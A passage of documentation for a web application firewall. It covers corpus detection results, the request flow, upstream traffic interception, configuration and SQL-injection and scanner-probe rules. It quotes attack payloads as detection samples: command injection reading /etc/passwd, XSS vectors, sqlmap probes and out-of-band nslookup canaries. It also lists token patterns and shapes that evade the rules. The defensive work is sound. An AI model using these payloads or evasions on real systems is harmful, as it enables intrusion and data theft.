  labels: a `HEAD /?protocol=authentication` from an MSIE 8 UA (201) and a URL
  carrying `%00` (101).
- **Misses** by DVWA module: reflected XSS 59 / 243 detected, SQLi 53 / 118,
  command execution 0 / 14 (`ip=127.0.0.1; cat /etc/passwd`, `ip=1|whoami`:
  shell metacharacters in an arbitrarily named parameter, which 310 does not
  read by design), file inclusion 7 / 10, upload 20 / 20; the non-DVWA samples
  67 / 243. Examples of what passes: `<xss onafterscriptexecute=alert(1)>`, the
  JSON `\u`-escaped and `\x`-escaped JS payloads, base64-wrapped template
  injection.

These are the numbers a rule change is measured against: re-run with
`--baseline` and read the changed samples. After the 2026-11-18 SQLi fixes:
block 114 (17.4%), block + challenge tiers 212 (32.3%), benign unchanged.

### Evasion corpus (GoTestWAF)

```bash
make waf-corpus-gotestwaf                                # fetch, export once, run
make waf-corpus-gotestwaf ARGS="--out /tmp/before.tsv"   # same options as above
```

BlazeHTTP mostly sends each attack once, plain. [GoTestWAF](https://github.com/wallarm/gotestwaf)
(MIT) sends each payload through **encoders** (`Base64Flat`, `URL`, `Plain`,
`JSUnicode`, `XMLEntity`) and **placeholders** (URL path / param, header,
User-Agent, urlencoded form, multipart, JSON, SOAP, XML, GraphQL, raw
requests). That is the question the [next] "Decoding / normalization
transforms" item (`docs/ROADMAP.md` §1) needs answered before a normalisation
changes.

`scripts/waf_corpus/gotestwaf.sh` fetches it at a pinned commit into
`~/.cache/cfm/`. It copies `scripts/waf_corpus/gotestwaf_export.go` (a
`//go:build ignore` file, outside CFM's build) into that checkout and runs it
with `go run`. The exporter builds every request with GoTestWAF's own encoders,
placeholders and `config.yaml` headers, as its Go client would, and writes each
one as a raw `.black` / `.white` file (`false-pos` = benign) plus a
`manifest.tsv` (file → set, case, placeholder, encoder, payload). Nothing is
sent over the network. Then `run.lua` runs on the files as on BlazeHTTP, so
everything under "What it measures" above holds here too. `go run` downloads
GoTestWAF's Go dependencies, which its `go.sum` verifies. gRPC cases are left
out (not HTTP/1.x).

**Exported once.** GoTestWAF picks a random parameter name for every request,
so the export is kept in the cache, keyed by the content of the test cases
and `config.yaml`, the exporter and the Go version (net/http writes the
requests); `--baseline` compares like with like only within one export.

**Read it as a detection corpus.** Its benign side is 141 short texts
(`testcases/false-pos`); BlazeHTTP and the fleet logs decide false positives.

#### Baseline: 2026-12-12, GoTestWAF `5daeba07`

820 requests: 679 attacks and 141 benign. The WAF saw 678 of the attacks (one
is nginx's 400) and all 141 benign.

| | attack (678) | benign (141) |
|---|---|---|
| block | 27 (4.0%) | 0 |
| block + challenge tiers | 82 (12.1%) | 1 (0.7%) |
| any, incl. logonly | 154 (22.7%) | 1 (0.7%) |

- **`Base64Flat` is 235 of the attacks, and 1 is detected.** Most of those
  misses are by design: a parameter holding a base64 blob is not an attack
  on an app that does not decode it, and decoding every value as base64
  would raise false positives everywhere. Without it, the enforcing rate is
  81 of 443 (18.3%).
- **By placeholder**, attacks detected (block or a challenge tier) of those
  sent:

  | Placeholder | Detected / sent |
  |---|---|
  | URL param | 46 / 145 |
  | URL path | 14 / 106 |
  | XML body | 6 / 9 |
  | urlencoded form | 5 / 160 |
  | multipart | 4 / 145 |
  | JSON | 4 / 78 |
  | User-Agent | 3 / 9 |
  | header | 0 / 11 |
  | raw request | 0 / 7 |
  | SOAP | 0 / 5 |
  | GraphQL | 0 / 4 |

  The body gap is mostly XSS: `rule_xss_body` (330) is `logonly` and
  matched 72 attacks.
- **Families with no enforcing hit:** NoSQL (50), LDAP (24), mail (24),
  SSI (24) and SSTI (24) injection, CRLF (7), and the `community-*kb`
  padded bodies. Those bodies are cut at `waf_body_max_len`, as on the edge.
- Since 2026-12-27 330 is `challenge_v2`, and a corpus request that carries no
  Referer of its own site is challenged; this baseline predates it.
- **The one benign hit** is 302 (`rule_xss`) on `JavaScript: Basics of
  JavaScript Language` in a URL parameter.

---

## Hit-rate measurement

The "Operating the WAF" section above covers the operator workflow. This
section documents the pipeline.

### Pipeline

```
[ cfm.lua ] every WAF check:
   waf_insp_incr(host)            # 2 shdict.incr ops per request (per-host + global)
   maybe_flush_waf_insp()         # 1 shdict.get; only one worker per minute wins
                                  # the SH:add lock and POSTs the snapshot
                  │
                  ▼  POST /nginx/waf/stats {rows:[{hour_unix, host, count}, ...]}
[ Go bridge ] handleWAFStats → SetWAFStatsHook → engine.RecordWAFInspected
                  │
                  ▼  UPSERT waf_inspected(hour_unix, host) ← absolute count
[ SQLite ] waf_inspected table (sparse, ~240 rows/day per host)
```

Each push carries the **absolute** value of the live shdict counter for the current hour. Repeated pushes for the same `(hour, host)` simply overwrite — `INSERT … ON CONFLICT DO UPDATE`. Lock TTL races are safe (idempotent).

### API: `/api/v1/waf/hit-rates`

```
GET /api/v1/waf/hit-rates?hours=24          # global, 24h
GET /api/v1/waf/hit-rates?hours=168&host=X  # per-vhost, 7 days
```

Response (one row per registered rule, even when `hits=0`):

```json
{
  "hours": 24,
  "host": "",
  "inspected_total": 1500000,
  "rules": [
    {"id": 320, "name": "rule_rce", "group": 3, "group_name": "injection",
     "reason_family": "WAF_RCE", "default_mode": "block",
     "hits": 12, "rate_pct": 0.0008, "promotion_hint": "ok_to_promote"},
    {"id": 101, "name": "rule_traversal", "group": 1, "group_name": "path",
     "hits": 75000, "rate_pct": 5.0, "promotion_hint": "noisy"}
  ]
}
```

Per-rule precision uses `json_extract(payload_json, '$.waf_rule_id')` so families with multiple rules (e.g. all `WAF_AUTH_BURST` tags) are counted separately. Events from before the rule-IDs PR have NULL `waf_rule_id` and are excluded from the per-rule view (they still appear in the legacy `WAFByRule` reason-aggregation).

### Hit log format

Every WAF trigger writes one JSON object per line to `cfm.waf.log`,
carrying enrichment (ASN / country) and the per-request forensic fields
(UA, Referer, Content-Type) that drive FP investigation.

```json
{"ip":"1.2.3.4","host":"example.com","uri":"/admin/upload",
 "method":"POST","action":"block","reason":"WAF_UPLOAD_FNAME:PHTML",
 "waf_rule_id":401,"ttl_sec":3600,
 "ua":"curl/7.81.0","referer":"","ct":"multipart/form-data; boundary=...",
 "asn":12345,"asn_name":"EXAMPLE-AS","country":"US"}
```

### Cost / regression notes

| Path | Cost | Notes |
|---|---|---|
| Per WAF check | ~3-5 µs | Two shdict incr + one get-and-compare; under 1% of the check. |
| Per flush (~1/min cluster-wide) | ~3 µs on the lock winner | Snapshot + RPC run in `ngx.timer.at(0, …)`, off the request path. |
| Per WAF trigger | ~50 µs | JSON encode of the forensic fields + one file write. |
| `/api/v1/waf/hit-rates` | <100 ms typical | `json_extract` is O(events in window); operator-pulled, never on the hot path. |

#### Body-aware scan path (php_wrappers / ssrf_proto / js_proto)

Measured through `_M.check` with the three body-aware rules on. "Plain JSON"
has no `%xx` (the common case); "%-encoded" forces the `url_decode_once` slow
path.

| Body | Content-Type | Effective cap | Per-request CPU |
|---|---|---|---|
| 2 KB plain JSON | application/json | 2 KB | ~10 µs |
| 30 KB plain JSON | text/plain | 2 KB (`other` budget) | ~11 µs |
| 30 KB plain JSON | application/json | 30 KB (`json` budget 32K) | ~71 µs |
| 500 KB plain JSON | application/json | 32 KB (`json` budget) | ~87 µs |
| 30 KB %-encoded | application/json | 30 KB | ~0.6 ms (two table-driven gsub passes) |

The end-to-end ceiling is `CFM_WAF_BODY_MAX_LEN` (default 32768,
`cfm_cfg.lua`). `normalize()` skips the gsub passes when the input has no `%`,
which JSON / multipart bodies almost never carry.

Wire fields are `omitempty` and the table is `CREATE TABLE IF NOT EXISTS`, so
upgrades need no migration. Kill switch: `CFM_WAF_STATS_ENABLE=0` disables the
hit-rate counters and flushing.

---

## Request flow

```
[ nginx: location-level dispatch ]
  ├─ /__cfm_challenge, /__cfm_verify, /cpanelwebcall, /cfm-admin/  → bypass cfm.lua
  ├─ \.(css|js|woff2?|ttf|eot|png|jpe?g|gif|webp|ico|map)$         → bypass cfm.lua, proxy to origin
  └─ everything else                                               ↓
[ access_by_lua: cfm.lua ]
  ├─ Step 0a1 /.well-known/ plain GET/HEAD (no query, no script ext) → origin (no WAF, no challenge)
  ├─ Step 0b/0c UA emergency, fingerprint deny
  ├─ POST resume
  ├─ Step 0d  cpanel./whm./webmail. + proxy subdomains reach cpsrvd + /cpsess<N>/ API path
  │            (cfm_panel_hosts.is_session_api, a subset of the panel ports' list)
  │                                    → origin (no WAF, no challenge)
  ├─ Step 1   validate cfm_clearance → clearance_allow (no return yet)
  ├─ Step 2   run WAF (always, regardless of clearance)
  │            ├─ block            → exit 403
  │            ├─ challenge + clearance → convert via post_clearance_action
  │            │                       (high-risk → block; else → logonly)
  │            ├─ challenge no clearance → challenge flow
  │            ├─ logonly          → log + push, then on to Step 2b like a clean request
  │            └─ waf.check raised → fail_open: log, on to Step 2b without the WAF;
  │                                  fail_closed: request_failure (500)
  ├─ Step 2b  honour clearance_allow → refresh cookie, allow origin (return)
  ├─ Step 2.5 forced_challenge for marked locations
  ├─ Step 3   bridge decision (Go side: ip/vhost/rule, fingerprint floor)
  └─ Step 4   allow (micro cache: never for a logonly hit or a WAF error)
```

Key invariants:

1. **WAF runs even with valid clearance** for any request that reaches `cfm.lua`. No dynamic payload reaches origin without inspection — except the two Step 0 carve-outs above (a plain `/.well-known/` fetch: GET / HEAD, no query string, no script extension in the path — anything else under the prefix is inspected, since 2026-10-09; and the cPanel API endpoints on a panel proxy host, which cpsrvd authenticates itself; FP case 11). The `/.well-known/` carve-out has a second side: the log-driven decision engine excludes the same requests from per-IP scoring (`isWellKnownChallengeExempt`, `engine.go`; both sides run `scripts/tests/fixtures/wellknown_exempt.txt`). Without it a CA's ACME/DCV validator, which hits many domains and many one-time token paths, trips the scanner heuristics and is flagged; under the since-retired per-IP challenge-DNAT that flag redirected the validator and broke SSL issuance. Any path-based challenge exemption needs the same two-sided treatment.
2. **Post-clearance challenge cannot loop.** Conversion happens before the action switch; the `challenge` branch in the WAF hit handler is unreachable when `clearance_allow=true`.
3. **POST replays are safe.** A resumed POST (`cfm_resumed_post`) is treated like any cleared client — `clearance_allow` keys on `clearance_ok` alone. A *cleared* replay runs the WAF (block-tier blocks; a challenge-tier hit is risk-downgraded by `post_clearance_action`) and then fast-paths to origin at Step 2b, so the stashed save is not lost. An *uncleared* replay that re-triggers a challenge still hits the `block_replayed` safety net (Step 2 challenge branch + Step 3) — the loop it exists to stop.
4. **CFM control endpoints bypass `cfm.lua`.** `/__cfm_challenge`, `/__cfm_verify` are exact-match nginx locations — no WAF, no challenge, no origin.
5. **Static-asset URIs bypass `cfm.lua`** (`.css/.js/.woff2?/.ttf/.eot/.png/.jpe?g/.gif/.webp/.ico/.map`). The `location` block in `cfm-edge.conf` skips the access phase and proxies straight to Apache. `.svg` is NOT in the bypass — it can carry script.

`X-CFM-Action` values for visibility:

| Value | Meaning |
|-------|---------|
| `allow_cookie` | No WAF hit, valid clearance, allowed |
| `logonly` | WAF logonly hit, then allowed by the later steps (until 2026-10-09 a logonly hit went straight to origin, skipping Steps 2.5-3; a later block / challenge / throttle now reports its own value) |
| `logonly_pc` | challenge converted to logonly under clearance, then allowed |
| `waf_error` | the WAF raised under `CFM_FAIL_OPEN` (logged `waf_error`), the request went on uninspected and was allowed by the later steps |
| `block` | Direct WAF block |
| `block_pc` | challenge converted to block under clearance + high-risk reason |
| `challenge` | WAF challenge, no clearance |
| `challenge_resume` | Challenge with POST-resume token (logged `up=cfm_challenge_resume`, never the origin's `cfm_apache`) |
| `block_replayed` | UNCLEARED POST replay re-triggered a challenge → 403 (a cleared replay is converted / fast-pathed instead) |
| `challenge_forced` | nginx-marked location forced challenge |

### Which request bodies the WAF reads (`cfm.lua` `waf_should_read_body`)

- **POST to an allowlisted path** (`.php`, `/wp-admin/`, `/wp-json/`, `/?wc-ajax=`, … — the list in
  `waf_should_read_body`): always read.
- **Any other POST/PUT/PATCH:** read when the Content-Type is inspectable (form, JSON, XML,
  multipart, `text/*`, or none at all) and the Content-Length is at most
  `CFM_WAF_BODY_READ_MAX_CL` (1 MiB).
- **POST on `location /` with no Content-Length (chunked, HTTP/2) or a larger one** (since
  2026-10-09): read too, because nginx buffers that location's bodies anyway (the conf sets
  `$cfm_body_buffered`). Only the first `CFM_WAF_BODY_MAX_LEN` (32 KB) is ever scanned.
  These bodies (and a `/?wc-ajax=` body the size / Content-Type rule would not have read, on a
  path off the allowlist, and a Magento SOAP body whose Content-Type is not inspectable) are
  **enforced like any other since 2026-12-22**: every rule acts at its own mode, bans included.
  Until then they were in burn-in. Read over 8 days on the 8 nodes (2026-12-15..22): 365 such
  bodies of 12.9 M, 0 would have been blocked or challenged, 1 logonly hit (418, a scanner's
  `POST /phpinfo`); the sampled ones were webmail attachments and customers' photo uploads to
  shops. A challenged body over the replay limit (512 KB) is lost, as on any other path.
  The way back to the burn-in (`body_buffered_enforce = false`, a second pass of the WAF) was
  used on no node and was removed on 2026-12-29; the key, left in a file, does nothing.
- A body the module cannot read (an HTTP/3 POST without Content-Length, and HTTP/2 on older
  lua-nginx-module builds) is left unread and logged as `waf_body_unread` (one a minute per
  IP); the request goes on through the other checks. Under `CFM_FAIL_OPEN=0` it gets a 500
  when the old gate would have read it (an allowlisted path); a body read only because the
  location buffers it stays unread, as before.

---

## Upstream interception — when traffic never reaches the WAF

The WAF, the challenge engine and the edge access log see only traffic that
reaches the edge listener. In full-DNAT mode: packet on 80/443 →
`inet cfm_redirect` prerouting DNATs it to 9080/9043 → edge proxy →
`cfm.lua`. **Anything that diverts the packet before our DNAT chain hides it
from the whole L7 stack** (no access-log line, no WAF, no challenge) while the
site keeps working, because the interceptor still proxies to Apache. It is
silent: you notice only by looking for log lines that are not there.

| Interceptor | Where | Effect |
|---|---|---|
| Entries in `/etc/cfm/cfm.dnat_bypass` | `inet cfm_redirect` itself, accept before the dport rules | Listed source IPs go straight to Apache. See `docs/dnat-bypass.md`. |
| **Imunify360 WebShield** | `ip nat` / `ip6 nat` PREROUTING at `dstnat` (-100), iptables-nft | DNATs matched sources (its `i360.ipv4.remote_proxy_static` set holds Cloudflare's ranges) to WebShield, which proxies to Apache. Runs *before* `cfm_redirect` when CFM is at `dstnat + 1` (-99, the default "Imunify-first" mode). |
| `NOTRACK` / `-j CT --notrack` in raw PREROUTING | raw (-300) | Untracked connections skip NAT, so the packet lands on Apache:443. A side effect of "keep CDN traffic out of conntrack" scripts. |

**Seen in production (2026-08-04).** On a cPanel host with CFM (DNAT, -99)
and Imunify360, Cloudflare-proxied domains produced no edge log lines, while
the same request forced to the origin IP (`curl --resolve`) was logged and
inspected. WebShield took every Cloudflare-sourced packet at -100; by -99 the
dport was no longer 80/443. `cfm.dnat_bypass` was empty and the edge conf
(realip from `CF-Connecting-IP`, `trusted_proxies.conf`) was correct.

### Diagnosis recipe

```bash
# 0) Our own chain first: bypass entries + priority
cfm dnat bypass list
cfm dnat                       # note "priority -99" vs "-101" in the State line
nft list table inet cfm_redirect

# 1) Everyone hooked at prerouting, in priority order (lowest runs first)
nft list ruleset | grep -B4 'hook prerouting'

# 2) Who intercepts by source? Look for DNAT/REDIRECT with a src match-set,
#    and check the packet counters climb while you curl through the CDN
iptables -t nat -L PREROUTING -n -v --line-numbers

# 3) Which ipsets hold the CDN ranges (Cloudflare: 173.245.48.0/20,
#    104.16.0.0/13, 172.64.0.0/13, 162.158.0.0/15, 198.41.128.0/17, ...)
ipset list i360.ipv4.remote_proxy_static 2>/dev/null | head

# 4) The one-shot verdict: curl through the CDN and see which PROCESS
#    owns the connection from the CDN edge IP
ss -tnp | grep <cdn-edge-ip>
#   httpd on :443            → NAT skipped entirely (notrack / raw accept)
#   imunify webshield nginx  → WebShield interception (check its logs too:
#                              /var/log/imunify360-webshield/)
#   cfm-edge on :9043        → traffic reaches us; problem is elsewhere
```

### Remedies

Pick who fronts web traffic; both stacks cannot do it for the same packet.

- **CFM-first:** `NFT_DNAT_PRIORITY = -101` in `/etc/cfm/cfm.conf`, then
  `cfm dnat on` (or restart cfm). A bare `cfm dnat on --priority -101` lasts
  only until the next restart, reboot or failsafe recovery, which apply
  cfm.conf's value. All traffic, CDN-sourced included, then flows through the
  edge with the real client IP from `CF-Connecting-IP`. WebShield stops
  seeing web traffic; CFM's challenge replaces its graylist challenge on
  80/443. `edge_health` check H (`web-dnat-order`) warns when a DNAT runs
  ahead while WebShield serves real traffic.
- **Imunify-first (-99, the default):** CDN-sourced traffic is served and
  logged by WebShield, not CFM. By design in this mode, not a CFM logging bug.
- **Disable WebShield** (`imunify360-agent config update
  '{"WEBSHIELD": {"enable": false}}'`): removes the -100 interception and
  keeps the rest of Imunify, so CDN traffic reaches CFM even at -99.

**"Never block Cloudflare" done right** needs no NAT-level exemption; CDN
traffic *should* pass through the edge:
- L4 never-block: CDN ranges in `cfm.ignore` / `cfm.allow`, which render in the
  **input** chain only and cannot hide traffic from the WAF.
- Real client IP: `real_ip_header CF-Connecting-IP` + `trusted_proxies.conf`
  at the edge; scoring, challenge and WAF then apply to the client.
- **Never put CDN ranges in `cfm.dnat_bypass`** (it is for cluster peers /
  WHM transfer sources, `docs/dnat-bypass.md`), and never exempt them from
  NAT / conntrack: either silently disables L7 inspection for every request
  via the CDN, so an attacker only has to put a domain behind Cloudflare to
  bypass the WAF.

---

## Configuration

| Var | Default | Allowed | Notes |
|-----|---------|---------|-------|
| `CFM_WAF_AFTER_CLEARANCE_CHALLENGE` | `logonly` | `block`, `logonly` | What a challenge becomes under clearance for noisy reasons. `challenge` is rejected. |
| `CFM_WAF_AFTER_CLEARANCE_HIGH_RISK` | `block` | `block`, `logonly` | What a challenge becomes under clearance for high-risk reasons. |
| `CFM_WAF_BODY_MAX_LEN` | `32768` | int bytes | Upstream body-read cap (`cfm_cfg.lua`). End-to-end ceiling for body-aware rules — see `body_scan_budget` below. Lowering it below the largest budget shrinks that budget too. |

#### `CFG.body_scan_budget` (Content-Type-keyed body scan budget)

Body-aware detectors (`php_wrappers`, `ssrf_proto`, `js_proto`) consume a normalized `args & body` string built once per request by `get_norm_ab()` in `cfm_waf.lua`. Each request picks its byte budget from `CFG.body_scan_budget` based on the request's `Content-Type`:

| Key | Default | Matches |
|---|---|---|
| `urlencoded` | `8192`  | `application/x-www-form-urlencoded` |
| `json`       | `32768` | a `json` subtype or `+json` suffix (`application/json`, `application/vnd.api+json`, `text/json`; since 2026-10-09, before that `application/json` only) |
| `multipart`  | `16384` | `multipart/form-data` |
| `xml`        | `16384` | an `xml` subtype or `+xml` suffix (`application/xml`, `text/xml`, `application/soap+xml`) |
| `other`      | `2048`  | Everything else (incl. unset / unknown / `text/plain`) |

Every type the header names counts and the largest budget wins (since 2026-10-09), so a
parameter naming another type (`application/json; x=multipart/form-data`) never shrinks it.

That budget caps the **body** side. The query side of the same string gets the request-line
budget (`uri_scan_len`, 8192) when that is larger (since 2026-10-09; on a GET the "other"
2 KB used to cap it, so query padding hid a payload). A JSON body (by media type, or one
that opens with `{` / `[`) has its printable `\u0020`-`\u007E` and `\/` escapes decoded first
(`util.json_unescape_ascii`; `\\` stays one unit, so Gutenberg's `\\u0027` stays text). Control
escapes (`\n`, `\t`, `\u000a` …) are not: the block editor saves a post's newlines as `\n`, and a
multi-line SQL example in a code block would read as an injection.
JSON / XML are matched by subtype or suffix (`/json`, `+json`, `/xml`, `+xml`): an office
document (`vnd.openxmlformats-…`) is a zip and keeps the 2 KB budget.

`CFG.max_scan_len` (default `2048`) is the legacy fallback used by callsites without header context — URI+args scans (`scan_str`) and body-only detectors invoked outside the engine's hot path. The 17+ standalone callsites in `cfm_waf_detectors.lua` still use it; only `get_norm_ab` is on the budget table today.

The `util.body_budget(headers)` helper is hardened against malformed user overrides (non-table values, missing keys, non-positive numbers, non-numeric values) — it falls back to `body_scan_budget.other`, then `CFG.max_scan_len`, then `2048`, so a bad `cfm_waf_config.lua` cannot crash the worker on every body-aware request.

High-risk reason families (matched by `:` prefix) are `_M.WAF_HIGH_RISK_REASONS` in `cfm_waf.lua` (the list is not copied here).
A reason in this list, when fired with `challenge` action under valid clearance, gets converted to `block` instead of `logonly`. Matched against the prefix before the first `:` so `WAF_RCE:REVERSE_SHELL:BASH_TCP` still hits.

### `IGNORE_IPS` / `IGNORE_NETS` (global allowlist for the Lua self-bypass)

`cfm.lua`'s `is_self_origin(ip)` short-circuits the WAF (and the rest of `cfm.lua`) before any rule runs. It honours three sources:

1. **Loopback / IPv4 link-local** (`127.0.0.0/8`, `::1`, `169.254.0.0/16`) — hard-coded. IPv6 link-local (`fe80::/10`) is **never** self, not even the node's own `fe80::` addresses: once the edge listens on IPv6 ([edge-ipv6.md](edge-ipv6.md)), a host on the same L2 segment could connect from any `fe80::` address and skip WAF, challenge and edge bans.
2. **Local interface IPs** of this box, written by `nft.go:writeSelfIPsLua()` to `/var/lib/cfm/lua/cfm_self_ips.lua`.
3. **`[global] IGNORE_IPS` / `IGNORE_NETS`** from `detectors.conf`, written by `detectors.IPIgnore.WriteLuaCache()` to `/var/lib/cfm/lua/cfm_ignore_nets.lua`. Same allowlist the Go challenge engine uses via `SetBypassFunc(ipIgnore.ShouldIgnore)` — wiring them through to the Lua WAF closes the operator-expectation gap where "WAF runs on traffic from my own subnet."

File format (precomputed for fast Lua matching, refresh TTL 30s):

```lua
return {
  generated_at = "2026-05-19T...",
  ips = { ["1.2.3.4"] = true, ["::1"] = true },
  v4_ranges = {
    { 1412837632, 1412837887 },  -- 84.54.49.0/24 as uint32 [first, last]
  },
  v6_ranges = {
    { "2a144280000100010000000000000000", 64 },  -- 2a14:4280:1:1::/64: network as 32 hex digits + prefix
  },
}
```

**IPv6 CIDRs** land in `v6_ranges`; `cfm_selfip.lua` expands the client address to the same 32 hex digits and compares the leading prefix bits. Until 2026-11 they were skipped (only exact IPv6 addresses in `IGNORE_IPS` reached the edge), so an IPv6 network in `IGNORE_NETS` was honoured by the Go challenge engine but still WAF-checked at the edge — and clients behind Cloudflare reach the edge with their own IPv6 address.

**Trigger:** the file is rewritten on every config reload that touches `[global]` (the same path that rebuilds `IPIgnore`), plus once on engine startup.

---

## SQLi blind-family expansion + body scan (rules 301 / 309)

**Why.** A sqlmap scan against the WHMCS ticket form (myip.gr support):
hundreds of tickets, one per payload, all in the urlencoded **body**, which
`rule_sqli` did not read.

**What shipped (2026-06-26):**
1. Both SQLi rules also run over the budgeted `args+body` string
   (`get_norm_ab()`) on POST requests (`cfm_waf.lua` §21 / §21b), not only
   `uri+args` (`get_scan_ua()`).
2. The time-based / boolean / error-based blind family, split by confidence
   (`cfm_waf_detectors.lua`):
   - **301 `rule_sqli`** (`WAF_SQLI`, `block`): `SQLI_BLIND_TOKENS`, the
     DBMS-unique primitives no ordinary word collides with: MSSQL
     `waitfor delay|time`; PostgreSQL `pg_sleep`; Oracle
     `dbms_pipe.receive_message` / `dbms_lock.sleep`; MySQL `now()=sysdate()`
     / `rlike sleep(` / `select sleep(` / `select(sleep(`; error-based `exp(~`;
     the boolean tail `=0+0+0+1`.
   - **309 `rule_sqli_blind_lexical`** (`WAF_SQLI_LEXICAL`, `block`):
     `SQLI_LEXICAL_TOKENS`, real primitives that also collide
     case-insensitively with legit code: `benchmark(`, `extractvalue(`
     (camelCase `extractValue(`), `updatexml(`, `floor(rand(` (valid PHP),
     `randomblob(`, and `or sleep(` / `and sleep(` / `,sleep(` / `(sleep(`.
     Kept separate so this word-colliding set could ship observe-only first.
3. Tokens match a whitespace/`+`-collapsed string, so a form-urlencoded space
   (`+` or `%20`) still hits the spaced tokens.

Tests: `scripts/tests/cfm_waf_sqli_test.lua` (captured payloads, per-DBMS
family, per-rule isolation, FP negatives).

### Rule 319 `rule_sqli_union_variant` (`WAF_SQLI_UNION_VARIANT`, `block`, ban held)

301 catches `union select` only when the keywords are adjacent after the
`+`/whitespace collapse. 319 (`detect_sqli_union_variant`) matches
`union<mid>select` for `mid` ∈ {` all `, ` distinct `, `(`, ``, `all`,
`distinct`} on the same comment-stripped, collapsed string: `union all
select`, `union distinct select`, `union(select`, `union/**/select` (collapses
to `unionselect`), `union/**/all/**/select`. Same value-terminator guard as
301: `union` must follow a value break (`[%d'"%)]`) or an operand keyword
(`null` / `true` / `false`), so prose like "credit union all selected" does
not fire.

**Mode.** Shipped `logonly` (2026-07-08), promoted to `challenge` and then
`challenge_v2` (2026-09-23) on pure sqlmap-style attack traffic, and to
`block` (2026-12-01) after a 7-day read of the 8 nodes: 449 hits from 438 IPs,
all sqlmap's `UNION ALL SELECT '<32 random>'-- <tag>` from the residential-proxy
scanner, no false positive. The ban is held (`RULE_319 = 0`: one request per
home IP), so it runs in the late group (`docs/waf-autoblock-design.md`).

**FP sources to watch** (from review): a camelCase identifier whose value
quote is the terminator (`{"widget":"unionSelect"}` / `unionAllSelect`); SQL
tutorial or DBA-forum content about the keyword; relational-algebra notation
(`(R1)union(select…)`); a technical search box (`?q=PostgreSQL 12 union all
select …`). If they show up, drop the empty- / `all`- / `distinct`-collapsed
camelCase branches (the FP-prone ones) rather than living with the noise.

**Not covered:** a backtick identifier break (`` `col`union all select ``, `` ` `` is not in the
shared terminator class); asymmetric single-side comments (`union/**/all
select`) and `union all(select`; a value-leading `?p=union all select…` (only
`=` before `union`), a deliberate miss to avoid noun-phrase FPs, as in 301.
None is a new block-path hole: 301 still blocks the adjacent form.

### Rule 334 `rule_sqli_shape` (`WAF_SQLI_SHAPE`, `block`, ban held) — SQLi shapes past the value-break guard

**Why (fleet sweep, 2026-12-21).** 301 / 319 fire on `union` only after a
value break (a digit, quote or paren). sqlmap appends its UNION probe to the
parameter's own value, and when that value ends in a letter or `=`, the probe
reaches the origin: `act=viewCat UNION ALL SELECT NULL,'<32 random>'-- x`,
`srsltid=AfmBO…xTd2I UNION ALL SELECT '<random>',NULL-- x`,
`fn=<base64>= UNION ALL SELECT …` (319 blocks the same payload when a quote
comes first). PhpRegexScanner/1.0 sends `xxl+union+all+select+exp(1),exp(1),…`.
The same scanner's PostgreSQL / Oracle / MSSQL probes
(`AND 6520=CAST((CHR(113)||CHR(106)…`, `IN (SELECT (CHAR(113)+CHAR(118)…`),
its `AND (261465987=261465987'` tautology, `ORDER BY 1-- -` after a letter,
and `/*!50000eXtracTvalUe/**4**/*/(` (the `/**4**/` comments hide
`extractvalue(` from 309) passed too. Most of it comes from the
residential-proxy pool 301 / 309 / 319 already see (one Greek home IP per
request).

**Measured.** The five shapes, as a Python mirror of the detector, over every
edge access log the 8 nodes still kept (live and rotated, path + query):
9 597 matches; 231 reached the origin; every match was an attack (sqlmap
or PhpRegexScanner), none a legitimate request. BlazeHTTP corpus
(`make waf-corpus`): 1 attack, 0 of 33 219 benign samples.

| tag | matches | reached the origin |
|---|---|---|
| `UNION_OPERAND` | 5 989 | 180 |
| `CHR_CONCAT` | 1 277 | 14 |
| `NUM_TAUTOLOGY` | 1 912 | 7 |
| `ORDER_BY_DASH` | 410 | 28 |
| `EXEC_COMMENT` | 9 | 2 |
| `SLEEP_SPACE` (added the same day, second read) | 26 | 19 |

**What it matches** (path + query only; the body carries
SQL consoles and code snippets):
- `UNION_OPERAND`: `union [all|distinct] [(] select` (also comment-collapsed,
  `unionselect`) whose select list opens with a SQL operand (`null`, a quoted
  string, a number, `0x…`, `@@var`, or a call such as `exp(1)`) closed by `,`,
  `)`, `&`, `#`, `--` or the end, whatever precedes `union`. The closed operand
  is what keeps prose out ("credit union all selected", "union select board",
  "the union select 1st team").
- `CHR_CONCAT`: `chr(N)||chr(N)` / `char(N)+char(N)`, read on the raw scan
  string, where `+` is kept.
- `EXEC_COMMENT`: a MySQL executable comment `/*!` / `/*M!` followed by a
  word.
- `NUM_TAUTOLOGY`: `and|or [(]N=N` with the same number of 3+ digits on both
  sides, closed like SQL (a quote, paren, `&`, `#`, `-`, the end, or a keyword
  glued on). `and 100=100 percent` (a space, then a word) does not count.
- `ORDER_BY_DASH`: `order by N-- -`, sqlmap's column count with its `-- -`
  comment, after any value (301's probe needs a value break).
- `SLEEP_SPACE`: `and|or|select [(] sleep (N)` with a space before the
  paren (`test' AND SLEEP (3) -- `, `(SELECT SLEEP (3))x`). 309's tokens are
  `sleep(`, so the spaced form passed, in a pretty-URL path
  (`/search/<term>`) as in the query. All 26 came from one scan of one site
  on mars; 19 were answered.

**Cost.** Each tag runs only after a plain find has seen its keyword; at most
16 `union`s per request are read (each reads ahead to its `&`), and the test
pins adversarial inputs (thousands of unclosed `union select '`, long digit
and separator runs) to well under a second for five rounds.

**Mode.** `block` since 2026-12-29 with the ban held (`RULE_334 = 0`): of 320
distinct requests in the kept logs none was a visitor's, and some of the
scanner's addresses pass the challenge. `challenge_v2` since 2026-12-22, logonly
for the day before. Burn-in read, 24 h on the 8 nodes: 57 hits as the headline
and 86 more behind 319's block, all attacks, 0 legitimate. It is
recorded last (`::done::`), see "Where 334, 335 and 336 run" below. Keep the
ban held, as 319's: the scanner's IPs are shared Greek homes (a real visitor on
the same address the same day was seen on 2026-12-21).

**Not covered:** Acunetix's `'nvOpzp; AND 1=1 OR (<'">…` (a `;` before `and`)
and anything in a POST body. (`/search/test' AND SLEEP(3)-- ` in a path is
309's, blocked; the spaced `SLEEP (3)` is `SLEEP_SPACE`.) Tests:
cfm-edge's `modules/cfm_waf/tests/body.rs`.

### Probe markers (335) and scanner User-Agents (336) — `WAF_PROBE`, `WAF_SCANNER_UA`, `block`, bans held

**Why (fleet sweep, 2026-12-21).** The same sweep ran the engine over
probes the access logs showed reaching the origin and found these caught by
no rule:
- Acunetix's out-of-band canaries (`&nslookup+hit<id>.bxss.me&`,
  `/\xfs.bxss.me?<host>`): 1 747 requests on one shop on earth, from about
  1 500 addresses, almost all answered; nuclei / interactsh `oast.*` hosts in
  `src=` / `url=` / `goto=` (bitrix open redirect to `interact.sh` on
  speedhost, answered).
- template-injection arithmetic read back by the scanner:
